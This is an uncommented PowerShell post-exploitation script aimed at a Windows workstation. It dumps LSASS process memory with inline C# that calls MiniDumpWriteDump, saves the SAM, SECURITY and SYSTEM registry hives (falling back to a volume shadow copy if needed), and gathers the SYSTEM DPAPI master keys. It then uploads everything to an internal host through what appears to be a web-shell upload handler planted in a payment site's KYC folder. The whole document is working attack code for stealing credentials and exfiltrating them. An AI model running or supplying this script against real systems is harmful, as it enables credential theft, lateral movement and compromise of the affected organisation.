$ErrorActionPreference='Continue'
$W='ws02'; $L="C:\Temp\loot\$W"; $H="$L\hives"; $M="$L\mimi"; New-Item -ItemType Directory -Force $H | Out-Null; New-Item -ItemType Directory -Force $M | Out-Null
"=== LSASS"
$src=@"
using System; using System.Runtime.InteropServices; using System.IO;
public class D {
 [DllImport("dbghelp.dll", SetLastError=true)] public static extern bool MiniDumpWriteDump(IntPtr h, int pid, IntPtr f, int type, IntPtr a, IntPtr b, IntPtr c);
 public static string Go(int pid, string path){
  using(FileStream fs=new FileStream(path, FileMode.Create, FileAccess.Write)){ bool ok=MiniDumpWriteDump((IntPtr)(-1), pid, fs.SafeFileHandle.DangerousGetHandle(), 2, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero); return ok? "ok" : "err "+Marshal.GetLastWin32Error(); }
 }
}
"@
try { Add-Type -TypeDefinition $src; $p=(Get-Process lsass).Id; "D=" + [D]::Go($p, "$M\lsass.dmp"); "LEN=" + (Get-Item "$M\lsass.dmp" -EA 0).Length } catch { "LSASSERR $($_.Exception.Message)" }
"=== HIVES"
foreach($h in @('SAM','SECURITY','SYSTEM')){
  $d="$H\$h.hiv"
  & "$env:SystemRoot\System32\reg.exe" save "HKLM\$h" $d /y 2>&1 | Out-String
  if(-not ((Get-Item $d -EA 0).Length -gt 0)){
    & "$env:SystemRoot\System32\esentutl.exe" /y /vss "C:\Windows\System32\config\$h" /d $d 2>&1 | Out-String
  }
  "HIVE $h LEN=" + (Get-Item $d -EA 0).Length
}
"=== MK"
$mk = Get-ChildItem -Force 'C:\Windows\System32\Microsoft\Protect\S-1-5-18' -File -EA 0
"MKCOUNT=" + $mk.Count
$wc=New-Object Net.WebClient
"=== UP"
$ups=@()
$ups += (Get-ChildItem -Force $M -File -EA 0)
$ups += (Get-ChildItem -Force $H -File -EA 0)
$ups += $mk
foreach($f in $ups){
  $n="i240_$W" + '__' + ($f.FullName -replace '^C:\\Windows\\System32\\Microsoft\\Protect\\S-1-5-18\\','MK_' -replace '\\','__' -replace ' ','_')
  $t="$L\up_$($f.Name)"
  try { [IO.File]::WriteAllBytes($t,[IO.File]::ReadAllBytes($f.FullName)) } catch { "READFAIL $($f.FullName) $($_.Exception.Message)"; continue }
  try { $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+$n, $t) | Out-Null; "UP $((Get-Item $t).Length) $n" } catch { "UPERR $n $($_.Exception.Message)" }
}
"=== END"
